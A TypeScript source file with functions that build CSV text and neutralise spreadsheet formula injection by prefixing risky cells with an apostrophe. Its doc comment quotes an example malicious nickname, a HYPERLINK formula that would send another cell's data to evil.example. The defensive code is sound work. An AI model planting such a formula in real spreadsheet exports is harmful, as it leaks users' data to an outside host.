/**
 * One CSV cell, quoted, and made inert for spreadsheets.
 *
 * Excel, Sheets and LibreOffice run a cell that starts with `=`, `+`, `-` or `@` (or a tab / carriage return
 * followed by one) as a formula — so a member whose nickname is `=HYPERLINK("https://evil.example/?"&B2,"x")`
 * would plant a live formula in every payroll export an admin opens (CSV/formula injection, CWE-1236). A leading
 * apostrophe makes the spreadsheet show the text as typed. Plain numbers, negative ones included, are left alone so
 * they stay numbers.
 */
export function csvCell(value: string): string {
  const isNumber = /^-?\d+(\.\d+)?$/.test(value)
  const inert = !isNumber && /^[=+\-@\t\r]/.test(value) ? `'${value}` : value
  return `"${inert.replace(/"/g, '""')}"`
}

/** Rows of cells as CSV text, every cell through {@link csvCell}. */
export function toCsv(rows: string[][]): string {
  return rows.map((row) => row.map(csvCell).join(",")).join("\n")
}
